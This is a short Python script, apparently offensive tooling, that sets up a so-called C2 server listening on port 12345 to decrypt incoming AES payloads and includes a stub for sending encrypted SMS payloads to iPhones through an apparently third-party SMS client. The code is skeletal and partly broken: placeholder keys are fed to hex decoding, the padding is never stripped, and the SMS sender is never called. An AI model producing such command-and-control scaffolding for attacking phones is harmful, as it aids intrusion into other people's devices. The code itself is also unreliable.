from gecosmsms import GecoSMSClient
import subprocess
import socket
import json
import threading
from Crypto.Cipher import AES
from base64 import b64encode, b64decode
import binascii

# Constants for the SMS payload and key
SMS_PAYLOAD = "YOUR_SPECIFIC_PAYLOAD"
ENCRYPTION_KEY = 'your-32-byte-encryption-key'
ENCRYPTION_IV = 'your-16-byte-initialization-vector'

# Set up the SMS client for sending messages to iPhones
sms_client = GecoSMSClient('YOUR_GECOSMS_API_KEY')

def decrypt_message(ciphertext):
    key = AES.new(binascii.unhexlify(ENCRYPTION_KEY), AES.MODE_CBC, binascii.unhexlify(ENCRYPTION_IV))
    decrypted_bytes = key.decrypt(b64decode(ciphertext))
    return decrypted_bytes.decode('utf-8')

def send_encrypted_sms(phone, encrypted_payload):
    sms_client.send(phone, b64encode(encrypted_payload).decode('utf-8'))

def listen_for_incoming_connections():
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.bind(('0.0.0.0', 12345))
    sock.listen()
    
    while True:
        client_sock, address = sock.accept()
        print(f"Incoming connection from {address}")
        data = client_sock.recv(1024).decode('utf-8')
        encrypted_payload = decrypt_message(data)
        print(f"Decrypted payload: {encrypted_payload}")
        # Process the decrypted payload as needed
        
        client_sock.close()

def setup_c2_server():
    threading.Thread(target=listen_for_incoming_connections).start()

if __name__ == "__main__":
    setup_c2_server()